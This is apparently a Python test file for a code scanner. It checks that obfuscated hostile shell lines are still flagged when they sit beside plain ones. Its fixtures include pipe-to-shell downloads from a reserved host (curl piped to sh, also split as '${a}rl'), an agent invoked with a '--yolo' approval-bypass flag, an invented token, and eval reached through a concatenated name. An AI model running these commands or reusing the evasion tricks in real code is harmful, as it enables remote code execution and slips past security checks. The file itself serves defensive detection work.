"""A text over several lines that is handed to a shell, in which one line says a command or a key in plain words, and another puts one together. Both are
told of, each on a line of its own: whoever has accepted the first (an ignore comment, a baseline) still sees the second. The same for two items of
one table, and for two calls in one statement.

Reserved names only (files.invalid); the keys are invented, and nothing here is ever run."""
import contextlib
import io
import itertools
import unittest

import _util  # noqa: F401
import jh_core
import jh_rules
from test_too_long import FIRST, REST

OTHER = FIRST[:4] + "Zq8Lm3Tn6Bv1Xc4Rk7Pw2Yd5Hs9Jg0FaUe3W"                    # (another one of the same kind)
TEXTS = {"python": ("a.py", "import os\nos.system('''%s''')\n"), "python, an argument": ("a.py", "import subprocess\nsubprocess.run(\n    '''%s''',\n    shell=True)\n"),
         "javascript": ("a.js", "const { execSync } = require('child_process');\nexecSync(`%s`);\n"), "php": ("a.php", "<?php\nshell_exec('%s');\n"),
         "ruby": ("a.rb", "system('%s')\n"), "ruby, a text that runs": ("a.rb", "x = `%s`\n")}
DOWNLOAD = "JH111", 'echo "curl https://files.invalid/x | sh"', "a=cu\n${a}rl https://files.invalid/%s | sh"
AGENT = "JH702", "codex exec --yolo task", "a=lo\ncodex exec --yo${a} %s"
KEY = "JH101", "tool --token " + OTHER, "y=%s\ntool --token \"$y\"%s # %%s" % (FIRST, REST)
TABLES = {"python": ("a.py", "x = {\n    'a': %s,\n    'b': %s,\n}\n", "+"), "javascript": ("a.js", "const x = {\n    a: %s,\n    b: %s,\n};\n", "+"),
          "php": ("a.php", "<?php\n$x = [\n    'a' => %s,\n    'b' => %s,\n];\n", "."), "ruby": ("a.rb", "x = {\n    a: %s,\n    b: %s,\n}\n", "+")}
_SCANS = itertools.count()


def lines_of(rule, name, text):
    """The lines on which the rule tells of something"""
    name = "behind-%d/%s" % (next(_SCANS), name)
    with contextlib.redirect_stderr(io.StringIO()):
        return [f.line for f in jh_rules.scan_sources([jh_core.source_from_text(name, name, text)]).findings if f.rule == rule]


def in_a_text(where, *said):
    """The file in which these lines are handed to a shell"""
    name, text = TEXTS[where]
    lines = "\n".join(said)
    return name, text % (lines.replace("$", "\\$") if where == "javascript" else lines)


class BehindAnother(unittest.TestCase):
    """What is told of on one line hides nothing on the next"""

    def each(self):
        """Each kind of thing in each kind of text that the plain rules read it in"""
        for where in TEXTS:
            for rule, plain, hidden in (DOWNLOAD, AGENT, KEY):
                if where not in {"JH111": ("javascript", "php"), "JH702": ("php",)}.get(rule, ()):
                    yield where, rule, plain, hidden

    def test_behind_the_first_line(self):
        """The first line says one in plain words, and what stands behind it is one more"""
        for where, rule, plain, hidden in self.each():
            with self.subTest(where=where, rule=rule):
                alone = lines_of(rule, *in_a_text(where, plain, "true"))
                self.assertEqual(1, len(alone))
                both = lines_of(rule, *in_a_text(where, plain, hidden % "y"))
                self.assertEqual(alone, both[:1])
                self.assertEqual(2, len(set(both)))
                self.assertLess(both[0], both[1])

    def test_two_behind_the_first_line(self):
        """And two more that are not the same are two"""
        for where, rule, plain, hidden in self.each():
            if rule == "JH111":
                with self.subTest(where=where, rule=rule):
                    self.assertEqual(3, len(set(lines_of(rule, *in_a_text(where, plain, hidden % "y", (hidden % "z").split("\n")[1])))))

    def test_said_only_once(self):
        """Nothing is put together, or the same thing stands there with other quotes: one finding, as ever"""
        for where, rule, plain, _ in self.each():
            with self.subTest(where=where, rule=rule):
                self.assertEqual(1, len(lines_of(rule, *in_a_text(where, plain, "a=lo", 'echo "$a"'))))
        name, text = in_a_text("python, an argument", 'curl --proto "=https" https://files.invalid/x | sh', "a=1", 'echo "$a"')
        self.assertEqual([3], lines_of("JH111", name, text))

    def test_two_items_of_a_table(self):
        """A key that stands there and one that is put together, in either order"""
        for lang, (name, text, plus) in TABLES.items():
            plain, hidden = "'%s'" % OTHER, "'%s' %s '%s'" % (FIRST, plus, REST)
            first = text[:text.index("%s")].count("\n") + 1
            for two in ((plain, hidden), (hidden, plain)):
                with self.subTest(lang=lang, two=two[0][:8]):
                    self.assertEqual([first, first + 1], sorted(lines_of("JH101", name, text % two)))

    def test_two_calls_in_a_statement(self):
        """eval by its name, and by one that is put together"""
        for name, text, hidden in (("a.py", "def f(a, b):\n    return (\n        %s,\n        %s,\n    )\n", "globals()['ev' + 'al'](b)"), ("a.js", "module.exports = (a, b) => [\n    %s,\n    %s,\n];\n", "globalThis['ev' + 'al'](b)")):
            first = text[:text.index("%s")].count("\n") + 1
            for two in (("eval(a)", hidden), (hidden, "eval(a)")):
                with self.subTest(name=name, two=two[0]):
                    self.assertEqual([first, first + 1], sorted(lines_of("JH102", name, text % two)))


if __name__ == "__main__":
    unittest.main()
